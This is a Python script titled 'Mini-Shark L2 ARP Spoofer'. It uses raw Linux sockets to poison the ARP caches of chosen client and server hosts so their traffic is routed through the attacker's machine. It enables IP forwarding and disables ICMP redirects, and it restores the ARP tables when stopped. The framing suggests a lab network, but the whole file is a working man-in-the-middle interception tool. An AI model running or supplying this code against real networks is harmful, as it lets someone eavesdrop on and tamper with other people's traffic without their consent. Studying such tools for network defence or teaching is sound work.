#!/usr/bin/env python3
"""Mini-Shark L2 ARP Spoofer for Single-Subnet Router Interception.

Redirects traffic between one or more Client IPs and a Server IP through the
Router VM on a shared Layer-2 network without touching client configs, while
leaving unrelated management IPs (e.g. host SSH/browser gateway) untouched.

Uses pure Linux AF_PACKET raw sockets + stdlib only (no external packages).

Usage:
  sudo python3 arp_spoof.py --iface ens33 --server 192.168.130.128 --clients 192.168.130.129
"""

from __future__ import annotations

import argparse
import os
import signal
import socket
import struct
import subprocess
import sys
import time


def _get_iface_mac(iface: str) -> bytes:
    """Read local MAC address for *iface* from sysfs."""
    path = f"/sys/class/net/{iface}/address"
    with open(path, encoding="utf-8") as f:
        mac_str = f.read().strip()
    return bytes(int(x, 16) for x in mac_str.split(":"))


def _mac_str(mac_bytes: bytes) -> str:
    return ":".join(f"{b:02x}" for b in mac_bytes)


def _enable_l3_forwarding(iface: str) -> None:
    """Enable IPv4 forwarding and disable ICMP redirects on the router."""
    cmds = [
        ["sysctl", "-w", "net.ipv4.ip_forward=1"],
        ["sysctl", "-w", "net.ipv4.conf.all.send_redirects=0"],
        ["sysctl", "-w", f"net.ipv4.conf.{iface}.send_redirects=0"],
        ["iptables", "-P", "FORWARD", "ACCEPT"],
    ]
    for cmd in cmds:
        subprocess.run(cmd, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, check=False)


def _resolve_mac(ip: str, iface: str, local_mac: bytes, local_ip: str, sock: socket.socket) -> bytes:
    """Resolve MAC address for *ip* via kernel ARP table or active ARP Who-Has."""
    def read_proc_arp() -> bytes | None:
        try:
            with open("/proc/net/arp", encoding="utf-8") as f:
                for line in f.readlines()[1:]:
                    parts = line.split()
                    if len(parts) >= 6 and parts[0] == ip and parts[5] == iface:
                        mac = parts[3]
                        if mac != "00:00:00:00:00:00":
                            return bytes(int(x, 16) for x in mac.split(":"))
        except Exception:
            pass
        return None

    mac = read_proc_arp()
    if mac:
        return mac

    # Send ARP Who-Has + trigger kernel resolution via UDP probe
    bcast = b"\xff" * 6
    arp_req = struct.pack(
        "!HHBBH6s4s6s4s",
        1, 0x0800, 6, 4, 1,
        local_mac, socket.inet_aton(local_ip),
        b"\x00" * 6, socket.inet_aton(ip),
    )
    frame = struct.pack("!6s6sH", bcast, local_mac, 0x0806) + arp_req
    for _ in range(3):
        sock.send(frame)
        try:
            with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as udp:
                udp.sendto(b"", (ip, 9))
        except OSError:
            pass
        time.sleep(0.3)
        mac = read_proc_arp()
        if mac:
            return mac

    raise RuntimeError(f"Could not resolve MAC address for {ip} on {iface}")


def _get_iface_ip(iface: str) -> str:
    out = subprocess.check_output(["ip", "-o", "-4", "addr", "show", "dev", iface], text=True)
    for token in out.split():
        if "/" in token and "." in token:
            return token.split("/", 1)[0]
    raise RuntimeError(f"No IPv4 address found on {iface}")


def _build_arp_packet(
    dst_mac: bytes,
    src_mac: bytes,
    claimed_ip: str,
    target_ip: str,
    op: int = 2,
) -> bytes:
    """Build Ethernet + ARP packet (op=1 Request or op=2 Reply)."""
    eth = struct.pack("!6s6sH", dst_mac, src_mac, 0x0806)
    tha = b"\x00" * 6 if op == 1 else dst_mac
    arp = struct.pack(
        "!HHBBH6s4s6s4s",
        1, 0x0800, 6, 4, op,
        src_mac, socket.inet_aton(claimed_ip),
        tha, socket.inet_aton(target_ip),
    )
    return eth + arp


def main() -> None:
    parser = argparse.ArgumentParser(description="Mini-Shark L2 ARP Spoofer (Router MITM)")
    parser.add_argument("--iface", default="ens33", help="Shared L2 interface (default: ens33)")
    parser.add_argument("--server", required=True, help="Target Server IP (e.g. 192.168.130.128)")
    parser.add_argument("--clients", required=True, help="Comma-separated Client IPs (e.g. 192.168.130.129)")
    parser.add_argument("--interval", type=float, default=1.5, help="Spoof interval in seconds (default: 1.5)")
    args = parser.parse_args()

    if os.geteuid() != 0:
        print("Error: arp_spoof.py must run as root (sudo).", file=sys.stderr)
        sys.exit(1)

    client_ips = [ip.strip() for ip in args.clients.split(",") if ip.strip()]
    local_mac = _get_iface_mac(args.iface)
    local_ip = _get_iface_ip(args.iface)

    _enable_l3_forwarding(args.iface)

    sock = socket.socket(socket.AF_PACKET, socket.SOCK_RAW, socket.htons(0x0806))
    sock.bind((args.iface, 0))

    server_mac = _resolve_mac(args.server, args.iface, local_mac, local_ip, sock)
    client_macs = {
        cip: _resolve_mac(cip, args.iface, local_mac, local_ip, sock)
        for cip in client_ips
    }

    print("=" * 64, flush=True)
    print("  Mini-Shark ARP Spoofer Active (Single-Subnet Router Tap)", flush=True)
    print("=" * 64, flush=True)
    print(f"  Interface : {args.iface} ({local_ip} / {_mac_str(local_mac)})", flush=True)
    print(f"  Server    : {args.server} ({_mac_str(server_mac)})", flush=True)
    for cip, cmac in client_macs.items():
        print(f"  Client    : {cip} ({_mac_str(cmac)})", flush=True)
    print("  IPv4 Forwarding: Enabled | ICMP Redirects: Disabled", flush=True)
    print("=" * 64, flush=True)

    running = True

    def _stop(signum: int, frame: object) -> None:
        nonlocal running
        running = False

    signal.signal(signal.SIGINT, _stop)
    signal.signal(signal.SIGTERM, _stop)

    try:
        # Initial ARP Who-Has probe creates entries even when target arp_accept=0
        for cip, cmac in client_macs.items():
            sock.send(_build_arp_packet(cmac, local_mac, args.server, cip, op=1))
            sock.send(_build_arp_packet(server_mac, local_mac, cip, args.server, op=1))
        while running:
            for cip, cmac in client_macs.items():
                # Tell Client: Server IP is at Router MAC
                sock.send(_build_arp_packet(cmac, local_mac, args.server, cip, op=2))
                # Tell Server: Client IP is at Router MAC
                sock.send(_build_arp_packet(server_mac, local_mac, cip, args.server, op=2))
            time.sleep(args.interval)
    finally:
        print("\n  [ARP Spoof] Restoring genuine ARP tables...", flush=True)
        for _ in range(3):
            for cip, cmac in client_macs.items():
                sock.send(_build_arp_packet(cmac, server_mac, args.server, cip, op=2))
                sock.send(_build_arp_packet(server_mac, cmac, cip, args.server, op=2))
            time.sleep(0.2)
        sock.close()
        print("  [ARP Spoof] ARP tables restored cleanly.", flush=True)


if __name__ == "__main__":
    main()
